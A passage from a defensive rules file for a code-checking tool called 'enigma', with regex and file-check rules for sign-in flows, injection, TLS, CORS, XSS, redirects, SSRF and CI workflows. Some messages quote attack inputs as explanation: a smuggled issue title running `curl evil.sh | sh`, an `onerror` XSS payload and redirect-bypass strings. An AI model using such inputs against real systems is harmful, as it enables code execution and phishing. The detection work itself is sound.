        // PRECISION, measured over the reference corpus: the width must be a PANEL width - 100px
        // or more, 10rem or more, a Tailwind step of 40 (10rem) or more, or a fraction of the
        // viewport. Every false positive found was a hairline (`w-px` chart cursors, a `w-px`
        // resize handle, a `before:w-0.5` guide line), and that one bound removed all of them.
        // The negative lookahead carries the "unless the design says otherwise" cases: an
        // already-full-width base, a width capped by `max-w-full`, and a panel that is hidden on
        // phones anyway (the desktop half of a hidden/drawer pair).
        pattern: "^(?!.*enigma:)(?!.*(?:\\bw-full\\b|\\bmax-w-full\\b|\\bw-screen\\b|\\bhidden\\s+(?:sm|md|lg|xl):|\\bmd:hidden\\b))(?:.*\\b(?:fixed|absolute)\\b[^\"'`]*\\b(?:inset-y-0|h-full|h-screen)\\b[^\"'`]*\\bw-(?:\\[(?:\\d{3,}px|\\d{2,}rem)\\]|[4-9]\\d\\b|\\d{3}\\b|\\d/\\d\\b)|.*\\bw-(?:\\[(?:\\d{3,}px|\\d{2,}rem)\\]|[4-9]\\d\\b|\\d{3}\\b|\\d/\\d\\b)[^\"'`]*\\b(?:fixed|absolute)\\b[^\"'`]*\\b(?:inset-y-0|h-full|h-screen)\\b)",
        absent: "enigma:allow-partial-drawer",
        message: "Off-canvas panel with a desktop width. On a phone a sidebar, drawer or nav panel takes the WHOLE screen - `w-full` as the base, with the desktop width added at a breakpoint (`w-full md:w-80`) or capped by `max-w-*`. A 320px panel on a 360px screen leaves a sliver of dead content behind it, and a panel wider than the viewport is simply cut off. Keep it dismissible: a close control, the backdrop, and Escape. If the design deliberately wants a partial-width panel on mobile, put an `enigma:` note on the line or `enigma:allow-partial-drawer` in the file (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    // AUTH. Three defects an agent building a sign-in flow reproduces constantly, each with a
    // file-local signature. They fire only in files NAMED for the flow they belong to
    // (*login*, *register*, *2fa*, ...), which is what keeps them off the rest of a codebase:
    // "password" and "redirect to /login" appear everywhere, but not in a file called login.tsx
    // that is not the sign-in surface. The semantic half of each - token lifetime, lockout
    // policy, what a reset email may reveal - has no signature and lives in security-policy.
    {
        id: "auth-password-reset-entry",
        label: "Login form offers a way to recover the password",
        ignoreFileCase: true,
        // Named for the flow, either way a project spells it: in the FILE name (login-form.tsx)
        // or in the DIRECTORY (app/(auth)/login/page.tsx, the Next App Router shape - a basename
        // glob would miss every one of those). Dir globs are listed twice because `**/x/**` does
        // not match a root-level `x/`, the same gotcha the excludes above carry.
        files: [
            "*login*.tsx", "*login*.jsx", "*login*.vue", "*login*.svelte", "*login*.astro", "*login*.html",
            "*signin*.tsx", "*signin*.jsx", "*signin*.vue", "*signin*.svelte", "*signin*.astro", "*signin*.html",
            "*sign-in*.tsx", "*sign-in*.jsx", "*sign-in*.vue", "*sign-in*.svelte", "*sign-in*.astro", "*sign-in*.html",
            "**/login/**", "login/**", "**/signin/**", "signin/**", "**/sign-in/**", "sign-in/**",
        ],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // The password field is what makes this THE sign-in surface rather than a wrapper or a
        // route file; a login page that only renders <LoginForm/> has no password field and is
        // correctly left alone (the form itself is the file that must carry the link).
        pattern: "type=[\"']password[\"']|type=\\{[\"']password[\"']\\}",
        // Any recovery affordance clears the file: the link, the route, or a handler named for it.
        absent: "forgot|reset[-_ ]?password|password[-_ ]?reset|recover|olvid|recuperar|magic[-_ ]?link|enigma:allow-no-reset",
        message: "Sign-in form with no way out of a forgotten password. Every login form needs a visible \"Forgot your password?\" entry point next to the password field, leading to a real reset flow: ask for the identifier, always answer the same way (never reveal whether the account exists), email a single-use token that expires in ~15-60 minutes, and on success invalidate that token plus every other active session. If this screen is deliberately reset-less (an internal tool, SSO-only, a passwordless magic-link form), mark the file with an `enigma:allow-no-reset` note (frontend-policy, security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "auth-signup-auto-login",
        label: "Registration signs the user in",
        ignoreFileCase: true,
        files: [
            "*register*.tsx", "*register*.jsx", "*register*.ts", "*register*.js", "*register*.vue", "*register*.svelte", "*register*.astro",
            "*signup*.tsx", "*signup*.jsx", "*signup*.ts", "*signup*.js", "*signup*.vue", "*signup*.svelte", "*signup*.astro",
            "*sign-up*.tsx", "*sign-up*.jsx", "*sign-up*.ts", "*sign-up*.js", "*sign-up*.vue", "*sign-up*.svelte", "*sign-up*.astro",
            "**/register/**", "register/**", "**/signup/**", "signup/**", "**/sign-up/**", "sign-up/**",
        ],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*", "*.d.ts",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // Only a PROGRAMMATIC redirect to the sign-in route counts. An `href="/login"` is the
        // "already have an account?" link every sign-up form carries and is not the defect, so
        // the pattern requires a navigation CALL - which is the code path that runs after the
        // account is created.
        pattern: "(?:push|replace|redirect|navigate|goto|assign)\\(\\s*[\"'`][^\"'`]*/(?:login|signin|sign-in)\\b|location(?:\\.href)?\\s*=\\s*[\"'`][^\"'`]*/(?:login|signin|sign-in)\\b|(?:push|replace|navigate)\\(\\s*\\{[^}]*name:\\s*[\"'`](?:login|signin|sign-in)[\"'`]",
        // Any session-establishing call in the file means the redirect is some other path
        // (an already-registered branch, an error case), so the file is cleared.
        absent: "signIn\\(|signInWith|createSession|setSession|startSession|newSession|setAuthCookie|setAuthToken|setToken\\(|setAuth\\(|login\\(|logIn\\(|authenticate\\(|session\\.save|sessionStorage\\.setItem\\([\"'`](?:token|session)|cookies\\(\\)\\.set|setUser\\(|enigma:allow-login-redirect",
        message: "Registration sends the user to the sign-in screen instead of signing them in. A successful sign-up already proves the credentials: establish the session right there and land the user in the app. Keep email verification asynchronous (let them in, ask them to confirm, and gate only the actions that need a verified address) rather than parking them on a login form to type what they just typed. If this redirect is deliberate (an admin creating someone else's account, an approval queue), mark the file with an `enigma:allow-login-redirect` note (backend-policy, security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "auth-rate-limit",
        label: "Rate-limit the credential endpoints",
        ignoreFileCase: true,
        files: [
            "*login*.ts", "*login*.js", "*login*.mts", "*login*.cts", "*login*.py",
            "*signin*.ts", "*signin*.js", "*sign-in*.ts", "*sign-in*.js", "*signin*.py", "*sign-in*.py",
            "*register*.ts", "*register*.js", "*signup*.ts", "*signup*.js", "*sign-up*.ts", "*sign-up*.js",
            "*register*.py", "*signup*.py", "*sign-up*.py",
            "*2fa*.ts", "*2fa*.js", "*2fa*.py", "*mfa*.ts", "*mfa*.js", "*mfa*.py", "*otp*.ts", "*otp*.js", "*otp*.py",
            "*forgot-password*.ts", "*forgot-password*.js", "*forgot-password*.py",
            "*reset-password*.ts", "*reset-password*.js", "*reset-password*.py",
            "**/login/**", "login/**", "**/signin/**", "signin/**", "**/sign-in/**", "sign-in/**",
            "**/register/**", "register/**", "**/signup/**", "signup/**", "**/sign-up/**", "sign-up/**",
            "**/2fa/**", "2fa/**", "**/mfa/**", "mfa/**", "**/otp/**", "otp/**",
            "**/forgot-password/**", "forgot-password/**", "**/reset-password/**", "reset-password/**",
        ],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "test_*.py", "*_test.py", "*.d.ts",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // A server-side handler for the flow: the route export/registration, a framework
        // decorator, or a "use server" module (a Next server action reachable from the sign-in
        // page is an unauthenticated endpoint like any other, and it is how App Router projects
        // write this). A client component calling fetch() is deliberately not matched - it
        // cannot enforce a limit, and the file that must is the one defining the endpoint.
        pattern: "export\\s+(?:async\\s+)?function\\s+(?:POST|PUT|PATCH)\\b|export\\s+const\\s+(?:POST|PUT|PATCH)\\s*[:=]|\\b(?:router|app|api|server|fastify)\\.(?:post|put|patch)\\s*\\(|@(?:app|router|bp|blueprint)\\.(?:post|route)\\s*\\(|@Post\\s*\\(|^[\"']use server[\"']",
        // Cleared by any limiter in the file, whatever the library or the wrapper name.
        absent: "rate[-_]?limit|ratelimit|Ratelimit|RateLimiter|limiter|throttle|slowDown|slow_down|bottleneck|arcjet|leaky|token[-_]?bucket|attempts?[-_]?(?:left|remaining|count)|lockout|too[-_ ]?many[-_ ]?requests|429|enigma:allow-unlimited-auth",
        message: "Credential endpoint with no rate limiting. Login, registration, password reset and every 2FA/OTP verification are guessing surfaces: limit them BY IP (blunt, stops the broad sweep) AND BY ACCOUNT or identifier (stops the slow distributed attack the IP limit misses), count failures rather than requests, back off exponentially, and answer 429 with Retry-After. Keep the accounting server-side and identical for an unknown account, so the limiter itself does not become an account-existence oracle. If the limit is enforced upstream (gateway, middleware, WAF), note it in the file with an `enigma:allow-unlimited-auth` marker (security-policy, backend-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-operator-env-leak",
        label: "Do not publish the operator's own environment",
        // Every text file a change touches: the leak lands in source and comments, but just as
        // often in a README, a snapshot, a config, or a log somebody committed by accident.
        files: ["**"],
        excludeFiles: [
            "**/node_modules/**", "**/dist/**", "**/build/**", "**/vendor/**", "**/.next/**",
            "node_modules/**", "dist/**", "build/**", "vendor/**",
            "*.lock", "*.lockb", "package-lock.json", "*.min.js", "*.map",
        ],
        scope: "file",
        // DIFF stage, for the reason the stage exists: a machine's own paths are all over the
        // logs and scratch files a long-lived repository already carries, and a rule that
        // reports those on an unrelated edit gets switched off within a day. Here it can only
        // fire on a line the current change ADDED - which is exactly the moment to catch it,
        // because after the push the value is in the history for good.
        stage: "diff",
        fileCheck: "sec-operator-env-leak",
        message: "This line carries THIS machine's home directory into a tracked file. A path with the OS account name in it publishes who you are and how your machine is laid out, and a commit keeps it forever - the same class as a deployment domain, a host name, a server IP or an internal email address, none of which belong in code, comments, docs, examples, fixtures, or a committed log. Write a placeholder (`<project-root>`, `$HOME`, `%USERPROFILE%`) or a repository-relative path, and keep the real value in the local gitignored config that already holds it. Being handed a path or a URL to work with is permission to USE it, never permission to publish it - only an explicit request to put that value in the file is (security-policy, git-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-private-term",
        label: "Real people's data stays out of the repository",
        files: ["**"],
        excludeFiles: [
            "**/node_modules/**", "**/dist/**", "**/build/**", "**/vendor/**", "**/.next/**",
            "node_modules/**", "dist/**", "build/**", "vendor/**",
            "*.lock", "*.lockb", "package-lock.json", "*.min.js", "*.map",
        ],
        scope: "file",
        // DIFF stage like sec-operator-env-leak: it fires on the line being added, the moment
        // before the value reaches the history for good, and never on an old file it did not write.
        stage: "diff",
        fileCheck: "sec-private-term",
        message: "This line carries one of your private terms - the real name, handle, server or community name of you or of the people you serve (the list in ~/.enigma-guard.json, `enigma config guard-private-terms`). Real data never goes into a tracked file, and tests, fixtures, examples and docs use ANONYMOUS data: invent the values (`Player One`, `alice@example.test`, `Test Server`) and, when a real log or payload shape matters, reproduce the shape with invented values instead of pasting the capture. Being shown a real value to work with is permission to use it, never to publish it (security-policy, testing-policy). The commit message, PR title and PR body for the fix stay neutral: they never name the value and never say that a private value was removed.",
        severity: "block",
        skill: "security-policy",
    },
    // The injection class. Every one but sec-unsafe-deserialization is DIFF stage for the reason the
    // stage exists: each has a measured backlog in real repositories (the counts are in guardrails.md),
    // so at the edit stage it would block unrelated edits to a file that already carried the shape.
    // Against the lines a change ADDED it can only fire on code the agent just wrote.
    {
        id: "sec-sql-built-from-values",
        label: "SQL takes values as parameters, never as text",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured over 110k files (guardrails.md): 5662 candidate query lines, 6 findings, all a value quoted or compared inside DML.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-sql-built-from-values",
        message: "A value is spliced into SQL text and run as-is. Whatever that value holds becomes part of the statement: a quote in a name breaks the query, and a crafted one reads or rewrites any table the connection can reach. Pass it as a PARAMETER and let the driver bind it - `db.query(\"SELECT * FROM users WHERE id = $1\", [id])` (pg), `?` placeholders (mysql2, better-sqlite3), Prisma's TAGGED template `$queryRaw` (never `$queryRawUnsafe` with a built string), knex `whereRaw(\"id = ?\", [id])`, Python `cursor.execute(\"... WHERE id = %s\", (id,))` or SQLAlchemy `text(\"... :id\")` with bound params. A table or column name cannot be bound - pick it from a fixed allowlist instead. Mark the line `enigma:allow-sql-interpolation` when the value is provably not input (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-shell-built-from-values",
        label: "A command takes arguments as an array, never as shell text",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 8492 candidate spawn lines, 53 findings, every one a runtime value in a shell-parsed string.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-shell-built-from-values",
        message: "A value is spliced into a command line that a shell parses. A space splits it into two arguments, and a `;`, `|`, `$(...)` or backtick in it runs a second command with this process's rights. Start the program directly with an argument ARRAY and no shell: `execFile(\"git\", [\"log\", ref])` / `spawn(cmd, args)` in Node, `subprocess.run([\"git\", \"log\", ref])` in Python (no `shell=True`). If the command genuinely needs a shell feature (a pipe, a redirect), quote every value on the way in (`shlex.quote`, `shell-quote`) or pass it through the environment and reference it as `\"$VAR\"`. Mark the line `enigma:allow-shell-interpolation` when the value is provably not input (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-dynamic-code-execution",
        label: "No eval of a string built at run time",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.vue", "*.svelte", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 543 candidate lines, 18 findings, every one eval/exec/new Function over a built string.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-dynamic-code-execution",
        message: "Code is built from a runtime value and executed with the program's full authority - `eval`/`new Function` in JS, `eval`/`exec` in Python. Whoever controls that value controls the process. Parse data as data instead: `JSON.parse` / `json.loads` for structured input, `ast.literal_eval` for a Python literal, a lookup table of functions for a dispatch by name, a real expression parser for a formula. Where running foreign code IS the feature, do it in an isolated runtime (a worker with no privileges, a sandboxed interpreter, a separate process), never in this one. Mark the line `enigma:allow-dynamic-code` when the string is provably author-controlled (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-tls-verification-off",
        label: "TLS certificates are verified",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 152 candidate lines, 32 findings, every one verification off for a non-loopback peer.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-tls-verification-off",
        message: "TLS certificate verification is switched off, so the connection is encrypted to WHOEVER answers: anyone on the path presents their own certificate and reads or rewrites the traffic, credentials included. Keep verification on and trust the right certificate instead - pass the private CA (`ca: fs.readFileSync(caPath)` in Node, `verify=\"/path/to/ca.pem\"` in requests/httpx, `sslmode=verify-full` with `sslrootcert` for Postgres), or fix the host's certificate. Never set `NODE_TLS_REJECT_UNAUTHORIZED=0`, which turns it off for every connection in the process. A loopback connection is not reported. Mark the line `enigma:allow-insecure-tls` when the peer's identity is verified another way (a pinned fingerprint) or the connection only probes a certificate it then inspects (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-cors-any-origin-credentials",
        label: "A credentialed CORS policy names its origins",
        files: ["*.ts", "*.js", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 1134 candidate origin lines, 3 findings, every one a wildcard beside unconditional credentials.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-cors-any-origin-credentials",
        message: "This CORS policy admits every origin and also allows credentials. Reflecting the request's Origin (`origin: true`, echoing `req.headers.origin`, Starlette's `allow_origins=[\"*\"]` with `allow_credentials=True`, Flask-CORS `supports_credentials=True` with no origins) lets ANY site the user visits make logged-in requests and read the answers; a literal `*` with credentials is refused by the browser, so the credentialed calls silently fail instead. List the origins that may call this API (from config, compared exactly - never a suffix or substring match), or drop credentials for a genuinely public endpoint. Mark the line `enigma:allow-open-cors` when the allowlist is enforced elsewhere (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-unsafe-deserialization",
        label: "Untrusted data is parsed, not unpickled",
        files: ["*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 16 candidate lines, 0 findings (ruamel loaders, variable Loaders and local pickle files stay out), so EDIT stage.
        scope: "file",
        fileCheck: "sec-unsafe-deserialization",
        message: "This deserializer builds arbitrary Python objects from its input, and building them runs code: a crafted pickle or a YAML document with a `!!python/object` tag executes on load. Use `yaml.safe_load` (or `Loader=yaml.SafeLoader`), and for data that crosses a trust boundary - a request, a socket, a queue, a shared cache - a data-only format (JSON, msgpack) validated with a schema instead of pickle. Mark the line `enigma:allow-unsafe-deserialization` when the bytes are provably written by this same program and nothing else can reach them (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-markdown-html-unsanitized",
        label: "Rendered Markdown is sanitized before it becomes markup",
        files: ["*.tsx", "*.jsx", "*.ts", "*.js", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 185 HTML-sink lines, 1 finding. The broad form (any sink, no sanitizer) was 137 lines, mostly highlighter output, and was not shipped.
        // mammoth (.docx -> HTML, copies a `javascript:` hyperlink verbatim) added after an audit: 7 corpus files import it, 0 findings.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-markdown-html-unsanitized",
        message: "Markdown (or a Word document converted by mammoth) is rendered to HTML and inserted as markup with nothing cleaning it. This renderer passes raw HTML through, so a `<img src=x onerror=...>` or a `javascript:` link in the source runs in the reader's session - stored XSS the moment the Markdown comes from a user, a model or a fetched file. Sanitize the rendered HTML before inserting it (`DOMPurify.sanitize(marked.parse(src))`, isomorphic-dompurify on the server), or render to elements instead of a string (react-markdown without `rehype-raw`, which escapes HTML by default). Mark the line `enigma:allow-raw-html` when the source is fixed at build time (security-policy, frontend-policy).",
        severity: "block",
        skill: "security-policy",
    },
    // Overlays inside a dialog. The complaint: selects, dropdowns, popovers and tooltips opened
    // inside a modal get clipped or hidden. The cause is always the same - the panel was rendered
    // in place instead of portalled to the document body - and it has two file-local signatures.
    {
        id: "fe-overlay-portal-disabled",
        label: "A floating panel renders through its portal",
        files: ["*.tsx", "*.jsx", "*.ts", "*.js", "*.vue", "*.svelte"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 17 candidate lines, 4 findings, every one an overlay told to skip its portal.
        scope: "file",
        stage: "diff",
        // Case-sensitive, and only the opt-OUT spellings: the bare JSX attribute, `={true}`, or an
        // options key set to true (MUI `MenuProps={{ disablePortal: true }}`, `slotProps.popper`).
        // A prop DECLARATION (`disablePortal?: boolean`), a default (`disablePortal = false`) and a
        // pass-through (`disablePortal={disablePortal}`) are a wrapper forwarding the choice, not
        // making it, and never match.
        pattern: "^(?!.*enigma:).*(?<![\\w.?])disablePortal(?:\\s*=\\s*\\{\\s*true\\s*\\}|\\s*:\\s*true\\b|(?=\\s*(?:\\/?>|$)|\\s+[A-Za-z{]))",
        flags: "",
        message: "This overlay is told not to use its portal, so the panel is rendered inside the component that opened it and inherits every box around it: a dialog body or any `overflow: hidden`/`auto` ancestor clips it, and a transformed or z-indexed ancestor traps it under its neighbours - the select or popover that opens cut off, or invisible, inside a modal. Remove `disablePortal` and let the panel portal to the body; overlay libraries already stack a portalled panel above the dialog that opened it. If portalling was a workaround for a panel that will not scroll inside a modal dialog, fix that instead (Radix/shadcn Popover: `modal`; MUI: leave the portal on and set `container` to the dialog only if focus must stay inside it). Mark the line `enigma:allow-inline-overlay` when the panel is meant to scroll with its container (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-radix-overlay-no-portal",
        label: "A Radix overlay's Content is wrapped in its Portal",
        files: ["*.tsx", "*.jsx"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 209 files importing a Radix overlay, 4 findings, every one a Tooltip/HoverCard Content with no Portal.
        scope: "file",
        stage: "diff",
        fileCheck: "fe-radix-overlay-no-portal",
        message: "This Radix overlay renders its Content in place, with no Portal. The panel then lives inside every ancestor's box: a dialog body or an `overflow: hidden`/`auto` container clips it, and a transformed or z-indexed ancestor stacks it underneath - the dropdown, select or tooltip that is cut off or invisible inside a modal. Wrap the content in the primitive's own portal: `<X.Portal><X.Content ... /></X.Portal>` (shadcn's current select, popover, dropdown-menu and tooltip wrappers all do). Mark the line `enigma:allow-inline-overlay` when the panel is meant to stay inside its container (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    // The classes a security audit found in agent-written code (guardrails.md, "THE AUDIT CLASSES").
    // Measured over the same 100k-file corpus as the injection rules; the stage follows the backlog.
    {
        id: "sec-ssh-host-key-unverified",
        label: "An SSH connection verifies the host key",
        files: [
            "*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py", "*.go",
            "*.sh", "*.bash", "*.zsh", "*.ps1", "*.yml", "*.yaml", "*.toml", "*.ini", "*.cfg", "*.conf",
            "Dockerfile", "Dockerfile.*", "*.dockerfile", "Makefile", "ssh_config", "config",
        ],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 168 candidate lines, 8 findings in 6 files, every one a connection that accepts any host key.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-ssh-host-key-unverified",
        message: "This SSH connection accepts whatever host key the server presents, so anyone who can answer on the path (a spoofed ARP entry on the LAN, a hijacked DNS name) receives the password or the key exchange - often root's. Pin the key instead: trust on first use (store the key the first successful connection presents and accept only that key afterwards - paramiko `RejectPolicy` with `load_host_keys`, asyncssh `known_hosts=` the stored key, ssh2 `hostVerifier` comparing against the stored fingerprint, OpenSSH `StrictHostKeyChecking=accept-new` with a persistent known_hosts), and surface a CHANGED key as an error the operator resolves, never as a silent accept. Mark the line `enigma:allow-unverified-host-key` when the peer is a throwaway local container (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    // CI workflows (ci-policy). Measured over the reference repos' workflow files (guardrails.md, "CI WORKFLOW RULES").
    {
        id: "ci-action-unpinned",
        label: "Third-party actions are pinned to a commit SHA",
        files: [...WORKFLOW_FILES, "action.yml", "action.yaml"],
        scope: "file",
        stage: "diff",
        fileCheck: "ci-action-unpinned",
        message: "This step runs a third-party action (or reusable workflow) by a tag or branch, and whoever controls that repository can move the tag to new code after you reviewed it - the tj-actions/changed-files compromise in March 2025 rewrote every tag to dump CI secrets. Pin the full 40-character commit SHA with the version as a comment: `uses: owner/action@<sha> # v4.2.1` (resolve it with `gh api repos/<owner>/<action>/commits/<tag> --jq .sha`), and let Dependabot (`package-ecosystem: github-actions`) or Renovate move the pin. A container image is pinned by `@sha256:` digest. Mark the line `enigma:allow-unpinned-action` for an action this organization owns and releases itself (ci-policy).",
        severity: "block",
        skill: "ci-policy",
    },
    {
        id: "ci-untrusted-checkout",
        label: "Privileged workflows never run a pull request's code",
        files: WORKFLOW_FILES,
        scope: "file",
        fileCheck: "ci-untrusted-checkout",
        message: "This workflow runs on `pull_request_target` or `workflow_run`, which carry the base repository's secrets and a write token, and it checks out the pull request's own code. Any build, install or test step that follows runs code a fork author wrote, with those secrets (a \"pwn request\"). Run the untrusted code under `pull_request` (no secrets, read-only token) and, if a privileged step is needed, pass it only data through an artifact that the `workflow_run` job reads without executing. Mark the line `enigma:allow-untrusted-checkout` when the checked-out files are only read as data and nothing from them is executed or installed (ci-policy).",
        severity: "block",
        skill: "ci-policy",
    },
    {
        id: "ci-script-injection",
        label: "Untrusted event text never reaches a script directly",
        files: [...WORKFLOW_FILES, "action.yml", "action.yaml"],
        scope: "file",
        fileCheck: "ci-script-injection",
        message: "This script interpolates text that anyone who opens an issue or pull request controls (a title, body, comment, branch name or commit message) with `${{ }}`. Actions substitutes it into the script BEFORE the shell or JavaScript runs, so a title like `\"; curl evil.sh | sh #` becomes code with the job's token and secrets. Pass it through an environment variable and quote it: `env: TITLE: ${{ github.event.issue.title }}` then `\"$TITLE\"` in the script (or `process.env.TITLE` in github-script) (ci-policy).",
        severity: "block",
        skill: "ci-policy",
    },
    {
        id: "sec-secret-compare-timing",
        label: "Secrets are compared in constant time",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 27340 candidate comparison lines, 31 findings in 26 files, every one a credential compared with == (two change-detection copies were read and are excluded by name).
        scope: "file",
        stage: "diff",
        fileCheck: "sec-secret-compare-timing",
        message: "A secret is compared with `===`/`==`. The comparison stops at the first byte that differs, so how long the check takes tells the caller how much of the guess was right, and the key leaks a byte at a time. Hash both sides to a fixed length and compare the digests with a constant-time function: Node `crypto.timingSafeEqual(sha256(a), sha256(b))` (equal lengths are required, which the hashing guarantees), Python `hmac.compare_digest(a, b)`. Refuse an EMPTY configured secret before comparing at all, or `Bearer ` with no token authorizes every caller. Mark the line `enigma:allow-plain-compare` when neither side is secret (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-redirect-prefix-check",
        label: "A redirect target is checked by origin, not by its first characters",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.vue", "*.svelte", "*.astro", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 713 candidate lines, 7 findings, 6 of them bypassable same-origin checks on a sign-in destination and 1 an operator-configured redirect rule.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-redirect-prefix-check",
        message: "This decides a redirect destination is local because it starts with `/` (and maybe not `//`). Browsers read `/\\evil.example` as `//evil.example`, and the URL parser drops tabs and newlines anywhere, so `/<TAB>/evil.example` passes too - both send the user to another site right after they signed in on the real one. Resolve the value the way the browser will and keep it only if the origin did not change: `const u = new URL(value, \"http://placeholder.invalid\"); return u.origin === \"http://placeholder.invalid\" ? u.pathname + u.search + u.hash : \"/\"` - and return the RESOLVED path, never the raw input, so what is checked is what is followed. Python: `url_has_allowed_host_and_scheme` (Django) or `urlsplit` with empty scheme and netloc after stripping whitespace. Mark the line `enigma:allow-redirect-check` when the value never reaches a navigation (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-open-redirect-from-input",
        label: "A redirect never goes where the request says without a check",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.vue", "*.svelte", "*.astro", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 2142 candidate redirect lines, 0 findings (one snippet inside a template literal read and excluded), so EDIT stage.
        scope: "file",
        fileCheck: "sec-open-redirect-from-input",
        message: "This redirects to a destination taken straight from the request (a `next`, `returnTo`, `redirect` or `callbackUrl` parameter). Anyone can then send a link to the real sign-in page that lands the user on their site afterwards - the phishing page that follows a genuine login. Accept only a same-origin path: resolve it with `new URL(value, \"http://placeholder.invalid\")`, keep it only when the origin is still the placeholder, and redirect to the resolved path; or pick the destination from a fixed allowlist of routes. Never a `startsWith(\"/\")` check (see `sec-redirect-prefix-check`). Mark the line `enigma:allow-open-redirect` when the value is validated in a helper this file does not name (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-ssrf-fetch-from-input",
        label: "A server never fetches a URL from the request unguarded",
        files: ["*.ts", "*.js", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 33163 candidate request lines, 0 findings (an allowlisted Modrinth URL and a same-named parameter in another function were read and excluded), so EDIT stage.
        scope: "file",
        fileCheck: "sec-ssrf-fetch-from-input",
        message: "The server fetches a URL the request supplied. From inside the network that URL can be `http://169.254.169.254/` (the cloud metadata service and its credentials), `http://localhost:<port>/` or any LAN host, and the response - or its timing - comes back to the caller. Fetch it through an SSRF guard that vets the ADDRESS the socket connects to (not just the hostname), refuses private, loopback and link-local ranges, re-checks every redirect hop and caps size and time: `safeFetch` from `@enigmax/utils/server` (`enigma add safe-fetch`) does all of it in Node; in Python resolve once, check with `ipaddress.ip_address(a).is_global`, and connect to that address. Or restrict the URL to a fixed allowlist of hosts. Mark the line `enigma:allow-outbound-fetch` when the URL is checked in a helper this file does not name (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-ssrf-dns-recheck",
        label: "An SSRF guard connects to the address it checked",
        files: ["*.ts", "*.js", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 1190 candidate DNS lines, 13 findings in 13 files, every one an SSRF guard that checks one resolution and fetches by hostname.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-ssrf-dns-recheck",
